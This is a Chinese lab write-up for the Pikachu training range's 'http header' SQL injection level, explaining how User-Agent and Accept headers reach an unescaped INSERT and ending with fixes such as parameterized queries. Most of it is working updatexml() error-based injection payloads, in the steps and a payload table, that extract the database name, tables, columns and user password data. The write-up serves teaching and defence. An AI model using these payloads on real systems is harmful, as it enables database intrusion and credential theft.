# "http header" 注入 —— 输入口不在页面，在请求头

- **原理**：登录成功后访问 `sqli_header.php` 时，后端把 `$_SERVER['HTTP_USER_AGENT']`、`$_SERVER['HTTP_ACCEPT']` 等请求头原样拼进 `insert` 语句存库，再回显「朋友，你好，你的信息已经被记录了」。所以这关的「输入框」不是页面表单、也不是 URL 参数，而是你发出去的请求头；本质仍是 **INSERT 注入** —— 写操作没有查询结果行，只能走 `updatexml()` 报错注入。
- **条件**：请求头字段直接拼进 SQL、未转义；占位参数为 `insert ... values(...,'$useragent','$httpaccept',...)`，可注的是客户端能自由填写的头（`User-Agent`、`Accept`）；报错原文对页面可见。
- **适用场景**：`insert`/`update` 里拼接 `HTTP_*` 系列服务器变量；考点在**找对那条请求、找对那个头**，以及认清 `-- ` 注释在此处会剪断后续字段，必须用配平。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → "http header" 注入 |
| 登录页 | `/pikachu-master/vul/sqli/sqli_header/sqli_header_login.php` |
| 注入页 | `/pikachu-master/vul/sqli/sqli_header/sqli_header.php`（登录后访问） |
| 账号 | `admin` / `123456` |
| 工具 | Burp Suite Repeater（要改的是请求头） |
| 目标 | 抓到「登录后那次干净的 GET」→ 在 `User-Agent` 末尾探路 → 配平 + `updatexml()` 带出库名、表名、字段名、数据 |

## 页面功能

关卡名里的「http header」指的是**从请求头传参**。页面显示的「朋友，你好，你的信息已经被记录了」，是把发过来的请求头信息存进数据库后再回显出来。

**1. 四个头直接取，无转义（第 28–38 行）**

```php
$useragent=$_SERVER['HTTP_USER_AGENT'];
$httpaccept=$_SERVER['HTTP_ACCEPT'];
$remoteaddr=$_SERVER['REMOTE_ADDR'];
$remoteport=$_SERVER['REMOTE_PORT'];
```

**2. 拼进 INSERT（第 40–42 行）—— 注入点**

```php
$query="insert into header(...) values(...,'$useragent','$httpaccept','$remoteaddr','$remoteport')";
$result=execute($link, $query);
```

`$useragent` 被夹在一对单引号里，后面紧跟着 `'$httpaccept'`、`'$remoteport'` 和右括号 `)` —— 这个尾部结构决定了收尾方式。

**3. 退出逻辑（第 45–49 行）**

`?logout=1` 那条是「点击退出」，会清 Cookie，不适合用来测注入。

**4. 哪些头能注**

| 字段 | 能不能注 | 原因 |
| --- | --- | --- |
| `User-Agent` | 能 | 客户端自由填写（`$_SERVER['HTTP_USER_AGENT']`） |
| `Accept` | 能 | 同上 |
| `REMOTE_ADDR` / `REMOTE_PORT` | 不能 | TCP 连接层由服务器决定，请求头里改不了 |

页面提示「跟 http 头里面有关的字段都可以测试一下」，指的就是 `User-Agent` / `Accept`。

## 前置知识点

**1. 本关与上一关是同一套手法**

| 对比项 | `"insert/update"` 注入 | `"http header"` 注入（本关） |
| --- | --- | --- |
| 语句类型 | INSERT / UPDATE | INSERT |
| 输入口 | 表单字段「住址」等 | 请求头 `User-Agent` / `Accept` |
| 回显通道 | 数据库报错文本 | 数据库报错文本 |
| 收尾 | 配平 `0' ... or '` | 配平 `' ... or '`（前面没有数字前缀） |
| `-- ` 能不能用 | 不能，会剪断 `)` | 不能，会剪断 `'$httpaccept'` 等后续字段 |

结论：写操作 → 无结果行 → `union` 出局 → `updatexml` 报错注入；尾部还有别的字段 → 注释法出局 → 配平。

**2. 请求头注入 ≠ 响应头注入**

请求头是你发出去的、可以改；响应头是服务器发回浏览器的、客户端改不了。本关改的是请求头里的 `User-Agent`，落点在服务端 SQL。

**3. 为什么用 Burp 而不是 F12**

F12 也能改（Network → Edit and Resend，或用 Network conditions 覆写 UA），但 Burp 可以反复微调、并排看原始请求与响应、自动带登录 Cookie、任意头都能改；而且浏览器对 `User-Agent` 这类头在 `fetch()` 里有限制，行为不统一。

## 与之相关的区别

同一组里，越往后的关卡越「不像表单」，但取数手法始终由语句类型决定。

| 关卡 | 语句 | 输入位置 | 能不能 `union` | 收尾 |
| --- | --- | --- | --- | --- |
| 数字型（POST） | `select` | POST 请求体 `id` | 能 | 无需闭合 |
| 字符型 / 搜索型 / XX型（GET） | `select` | URL 参数 | 能 | `' ` / `%' ` / `') ` |
| `"insert/update"` | `insert` / `update` | 表单字段 | 不能 | 配平 `0' ... or '` |
| `"delete"` | `delete` | URL `id`（数字型） | 不能 | 无需闭合 |
| `"http header"`（本关） | `insert` | **请求头** | 不能 | 配平 `' ... or '` |

## 测试流程

**步骤 1：登录拿 Cookie**

Burp 抓 `POST /vul/sqli/sqli_header/sqli_header_login.php`（`username=admin&password=123456&submit=Login`）。这条只是拿登录态，**不是注入点**。

**步骤 2：抓正确的记录请求**

浏览器登录成功后跳转 `sqli_header.php`，抓那条干净的 GET，Send to Repeater。

本关最容易跑偏的地方就在这里 —— 三个硬条件缺一不可：

1. `GET`，路径正好是 `sqli_header.php`，后面**不带** `?logout=1`、不带任何参数；
2. 带 `Cookie: ant[uname]=admin; ant[pw]=...; PHPSESSID=...`（已登录态）；
3. 响应是「朋友，你好，你的信息已经被记录了」那一屏。

稳拿办法：先点「点击退出」再重新登录，登录成功跳转那一刻，HTTP history 里最后那条干净的 `GET /pikachu-master/vul/sqli/sqli_header.php` 就是它。

**步骤 3：测报错通道**

在 `User-Agent` 整行末尾（`Firefox/162.0` 后面）加一个英文单引号 `'`，Send：

```text
User-Agent: Mozilla/5.0 ... Firefox/162.0'
```

Response 吐出 SQL 语法错原文，报错 `near` 后面是 `text/html,application/xhtml+xml...` 那段（也就是下一个字段 `Accept` 的值）→ 报错通道确认。

注意两点：Burp 里 `User-Agent` 折成两行显示，但它是**同一个头**，`'` 加在整行末尾，别加在换行中间；必须是英文直引号 `'`，不是中文弯引号 `’`。

**步骤 4：配平法 + updatexml 带出库名**

把末尾单独那个 `'` 扩成：

```text
' or updatexml(1,concat(0x7e,(select database())),1) or '
```

拼进后端后：

```sql
values(...,'' or updatexml(1,concat(0x7e,(select database())),1) or '','text/html,...','$remoteport')
```

Send → `XPATH syntax error: '~pikachu'`。

**为什么不能用 `-- `**：`User-Agent` 后面还跟着 `,'$httpaccept','$remoteport')`，注释会把后半截剪断导致语法错；得靠末尾 `or '` 与原闭合引号配平。

**步骤 5：外壳固定，只换中间子查询**

`' or updatexml(1,concat(0x7e,( ... )),1) or '` 整段不动，只换括号里的子查询：

- 查表名：`' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database())),1) or '`
- 查「表名:字段名」：`' or updatexml(1,concat(0x7e,(select group_concat(table_name,0x3a,column_name) from information_schema.columns where table_schema=database())),1) or '`
- 取数据：`' or updatexml(1,concat(0x7e,(select group_concat(用户名字段,0x3a,密码字段) from 目标表名)),1) or '`

取数据用的表名、字段名，从「表名:字段名」那一步的输出里挑。

三条铁律：

1. 子查询里不能再出现单引号，冒号用 `0x3a`，库名用 `database()`；
2. `updatexml` 一次最多带出 32 个字符，超长用 `substr(...,1,31)`、`substr(...,32,31)` 分段取，或加 `limit 0,1` 一条条拿；
3. 末尾 `or '` 配平不能省。

## Payload

| 目的 | payload（填在 `User-Agent` 末尾） | 预期现象 |
| --- | --- | --- |
| 基准 | 原 UA 不变 | 「朋友，你好，你的信息已经被记录了」 |
| 测报错通道 | `...Firefox/162.0'` | `You have an error in your SQL syntax ... near 'text/html,...'` |
| 库名 | `' or updatexml(1,concat(0x7e,(select database())),1) or '` | `XPATH syntax error: '~pikachu'` |
| 表名 | `' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database())),1) or '` | `~表名列表` |
| 表名+字段 | `' or updatexml(1,concat(0x7e,(select group_concat(table_name,0x3a,column_name) from information_schema.columns where table_schema=database())),1) or '` | `~表名:字段名,...` |
| 取数据 | `' or updatexml(1,concat(0x7e,(select group_concat(username,0x3a,pw) from member)),1) or '` | `~admin:...` |
| 分段取（超 32 字符） | `' or updatexml(1,concat(0x7e,(select substr(group_concat(username,0x3a,pw),1,31) from member)),1) or '` | 前 31 字符 |
| Accept 头同法 | 把上面整段放进 `Accept:` 末尾 | 同样返回 `XPATH syntax error` |

## 操作步骤

1. 用 `admin` / `123456` 登录，Burp 抓到登录 POST（只拿 Cookie）。
2. 登录成功跳转时抓 `GET /pikachu-master/vul/sqli/sqli_header/sqli_header.php`（无参数、带登录 Cookie），Send to Repeater。
3. `User-Agent` 末尾加一个英文 `'`，Send 看是否吐出语法错，确认报错通道。
4. 把 `'` 扩成 `' or updatexml(1,concat(0x7e,(select database())),1) or '`，拿库名。
5. 固定外壳，依次换子查询取表名、`表名:字段名`、数据；超 32 字符用 `substr()` 分段。
6. 需要时把同样的 payload 放进 `Accept` 头验证另一条通道。

## 踩坑记录

1. **别把「请求头注入」当成「响应头注入」**：改的是自己发出去的请求头，不是服务器返回头。
2. **别在登录请求上注**：`sqli_header_login.php` 只负责给 Cookie。
3. **别抓 `?logout=1`**：那是退出链接，会清 Cookie。
4. **认准干净 GET**：路径正好 `sqli_header.php`、无参数、带 `ant[uname]=admin` 的 Cookie。
5. **Burp 里 `User-Agent` 折行是同一个头**：`'` 加在整行末尾，别加在换行中间。
6. **必须英文直引号 `'`**：中文弯引号 `’` 只是普通字符，不报语法错（insert/update 关踩过）。
7. **收尾用配平法，不用 `-- `**：后面还有 `Accept` 和 `)`，注释会剪断。
8. **`REMOTE_ADDR` / `REMOTE_PORT` 改不了**：TCP 层决定，只能注 `User-Agent` / `Accept`。
9. **`concat` 只算串、`updatexml` 才印出**：`0x7e` 保证非法 XPath + 方便定位；一次最多 32 字符。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| Repeater 里发出去还是跳登出/无回显 | 抓的是 `?logout=1` 或丢了 Cookie；重新登录抓干净 GET |
| 加 `'` 没报错、页面正常 | 用了中文弯引号，或 `'` 加在折行的中间；改英文直引号并放整行末尾 |
| 报语法错但 `near` 后面是 `'` 或空 | 引号位置不对；`near` 指向 `text/html,...` 才说明 UA 提前闭合 |
| 用 `-- ` 后报语法错 | 注释剪断了 `'$httpaccept','$remoteport')`；改配平 `... or '` |
| 只返回 `~` 后面一小截 | `updatexml` 32 字符上限；`substr()` 分段或 `limit` 逐条 |
| `XPATH syntax error` 内容为空 | 子查询无结果，表名/字段名写错 |
| 改了 `X-Forwarded-For` 之类没反应 | 源码只取 UA / Accept / REMOTE_ADDR / REMOTE_PORT，其它头没参与拼接 |
| 想改 `REMOTE_ADDR` 无效 | 这两个值来自 TCP 连接，请求头改不动 |

## 疑问与解决全记录

| # | 当时的疑问 / 现象 | 原因与解决 |
| --- | --- | --- |
| 1 | 这道题是不是在响应头注入？ | 不是，是请求头注入。响应头是服务器发给浏览器的、客户端改不了；本关是把请求头 `User-Agent`/`Accept` 拼进 INSERT，落点在 SQL |
| 2 | 为什么在 BP 改 agent，不在 F12 改 HTTP？ | F12 也能改（Network → Edit and Resend / Network conditions 覆写 UA），但 BP 可反复微调、并排看原始请求与响应、自动带登录 Cookie、任意头都能改；且浏览器对 `User-Agent` 这类头在 `fetch()` 里有限制，行为不统一 |
| 3 | 抓到了 `POST .../sqli_header_login.php` | 这是登录请求，只用来拿 Cookie，不是注入点；注入发生在登录成功后的 `sqli_header.php` |
| 4 | 抓到了 `GET .../sqli_header.php?logout=1` | 这是「点击退出」链接（源码第 45 行），会清空登录 Cookie，不适合测注入；把 `?logout=1` 删掉，或重新登录抓干净的 GET |
| 5 | 到底要抓什么？ | 只抓 `GET /pikachu-master/vul/sqli/sqli_header.php`（无参数）+ 带登录 Cookie + 响应含「你的 user agent」的那一条 |
| 6 | 为什么在 `User-Agent` 末尾加 `'`？ | 后端 `values(...,'$useragent',...)` 把整串 UA 包在一对单引号里；补一个 `'` 让引号变奇数、配对坏掉，MySQL 抛语法错，用于确认输入真进了 SQL |
| 7 | 请求头里有完整的 useragent？ | 对，`User-Agent:` 后整串由 `$_SERVER['HTTP_USER_AGENT']` 原封不动取出拼进 SQL；`User-Agent` 就是这关的输入框 |
| 8 | 加了 `'` 后页面报语法错，`near 'text/html,...'` | 报错通道确认成功；`near` 后面是下一个字段 `Accept` 的值，说明 UA 那个 `'` 提前结束了字符串、把后半截当代码解析了 |
| 9 | 下一步怎么带出数据 | 把 `'` 扩成 `' or updatexml(1,concat(0x7e,(select database())),1) or '`，配平收尾，得 `XPATH syntax error: '~pikachu'` |

## 原理总结

1. **输入口可以不在页面**：表单、URL、Cookie、请求头都是后端取值的来源，找到「哪个变量被拼进 SQL」才是关键。
2. **语句类型决定手法**：INSERT 无结果行 → `union` 出局 → 报错注入。
3. **尾部结构决定收尾**：UA 后面还接 `'$httpaccept','$remoteport')` 和多层括号，只能用 `or '` 配平，不能用 `-- `。
4. **报错位置是判断线索**：`near` 后面出现 `text/html,...` 说明 UA 的 `'` 提前闭合并把后续字段当成代码，反过来证明拼接位置在 UA 处。
5. **可注的头受限于源码**：只有客户端能自由填写、且被拼进 SQL 的头才有效，`REMOTE_ADDR` / `REMOTE_PORT` 来自连接层，永远改不动。

## 修复方案

1. **参数化查询（首选）**：把四个头当成值绑定，`insert` 结构不再受内容影响。
2. **转义后再拼接**：`mysqli_real_escape_string` 处理 `$useragent`、`$httpaccept`（过渡手段）。
3. **白名单与长度限制**：UA/Accept 截断到合理长度并过滤引号、括号等字符；日志表本身不需要存全额原文。
4. **关闭报错回显**：`execute()` 不把 `mysqli_error()` 打到页面，改为写日志，报错注入即失去通道。
5. **数据库最小权限**：记录日志的账号只给该表的 insert 权限，避免注入后读取 `information_schema` 和业务表。

- **Flag**：`________`
